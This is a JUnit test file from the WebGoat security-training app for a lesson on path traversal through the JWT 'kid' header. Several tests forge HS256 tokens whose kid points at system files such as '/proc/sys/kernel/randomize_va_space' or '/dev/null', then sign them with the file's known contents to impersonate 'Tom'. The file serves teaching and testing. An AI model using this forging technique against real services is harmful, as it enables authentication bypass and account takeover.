/*
 * SPDX-FileCopyrightText: Copyright © 2026 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.lessons.jwt.claimmisuse;

import static java.nio.charset.StandardCharsets.UTF_8;
import static org.hamcrest.Matchers.containsString;
import static org.hamcrest.Matchers.is;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

import io.jsonwebtoken.Jwts;
import io.jsonwebtoken.SignatureAlgorithm;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.owasp.webgoat.container.plugins.LessonTest;
import org.springframework.test.web.servlet.ResultActions;
import org.springframework.test.web.servlet.setup.MockMvcBuilders;

class JWTHeaderKIDPathTraversalEndpointTest extends LessonTest {

  private static final String TOKEN_JERRY =
      "eyJ0eXAiOiJKV1QiLCJraWQiOiJ3ZWJnb2F0X2tleSIsImFsZyI6IkhTMjU2In0.eyJpc3MiOiJXZWJHb2F0IFRva2VuIEJ1aWxkZXIiLCJpYXQiOjE3NzczODQ4NjEsImV4cCI6MjIxOTIzNDQ2MSwiYXVkIjoid2ViZ29hdC5vcmciLCJzdWIiOiJqZXJyeUB3ZWJnb2F0LmNvbSIsInVzZXJuYW1lIjoiSmVycnkiLCJFbWFpbCI6ImplcnJ5QHdlYmdvYXQuY29tIiwiUm9sZSI6WyJDYXQiXX0.pHp2yWluXkBnYboI6gd3BMdKXO6SQ0eELDB84sB-nk4";

  @BeforeEach
  void setup() {
    this.mockMvc = MockMvcBuilders.webAppContextSetup(this.wac).build();
  }

  @Test
  void solveWithTraversalToAFileWithKnownContent() throws Exception {
    deleteWith(token("../../../proc/sys/kernel/randomize_va_space", "Tom", "2"))
        .andExpect(jsonPath("$.lessonCompleted", is(true)));
  }

  @Test
  void solveWithAnAbsolutePath() throws Exception {
    deleteWith(token("/proc/sys/kernel/randomize_va_space", "Tom", "2"))
        .andExpect(jsonPath("$.lessonCompleted", is(true)));
  }

  @Test
  void jerrysOwnTokenDeletesJerry() throws Exception {
    deleteWith(TOKEN_JERRY)
        .andExpect(jsonPath("$.lessonCompleted", is(false)))
        .andExpect(jsonPath("$.feedback", is(messages.getMessage("jwt-final-jerry-account"))));
  }

  @Test
  void anotherUserThanTomDoesNotSolve() throws Exception {
    deleteWith(token("../../../proc/sys/kernel/randomize_va_space", "Sylvester", "2"))
        .andExpect(jsonPath("$.lessonCompleted", is(false)))
        .andExpect(jsonPath("$.feedback", is(messages.getMessage("jwt-final-not-tom"))));
  }

  @Test
  void aMissingKeyFileShowsTheFullPath() throws Exception {
    deleteWith(token("unknown", "Tom", "secret"))
        .andExpect(jsonPath("$.lessonCompleted", is(false)))
        // The output is JSON escaped on the server; the browser removes the backslashes again.
        .andExpect(jsonPath("$.output", containsString("\\/opt\\/webgoat\\/keys\\/unknown")));
  }

  @Test
  void anEmptyKeyFileExplainsWhyItCannotBeUsed() throws Exception {
    deleteWith(token("../../../dev/null", "Tom", "anything"))
        .andExpect(jsonPath("$.lessonCompleted", is(false)))
        .andExpect(jsonPath("$.feedback", is(messages.getMessage("jwt-kid-path-empty-key"))));
  }

  @Test
  void aWrongKeyForTheFileDoesNotSolve() throws Exception {
    deleteWith(token("../../../proc/sys/kernel/randomize_va_space", "Tom", "3"))
        .andExpect(jsonPath("$.lessonCompleted", is(false)))
        .andExpect(jsonPath("$.feedback", is(messages.getMessage("jwt-invalid-token"))));
  }

  @Test
  void anUnsignedTokenDoesNotSolve() throws Exception {
    deleteWith(".eyJ1c2VybmFtZSI6IlRvbSJ9.")
        .andExpect(jsonPath("$.lessonCompleted", is(false)))
        .andExpect(jsonPath("$.feedback", is(messages.getMessage("jwt-invalid-token"))));
  }

  private ResultActions deleteWith(String token) throws Exception {
    return mockMvc
        .perform(post("/JWT/kid-path/delete").param("token", token))
        .andExpect(status().isOk());
  }

  private static String token(String kid, String username, String key) {
    return Jwts.builder()
        .setHeaderParam("kid", kid)
        .claim("username", username)
        .signWith(SignatureAlgorithm.HS256, key.getBytes(UTF_8))
        .compact();
  }
}
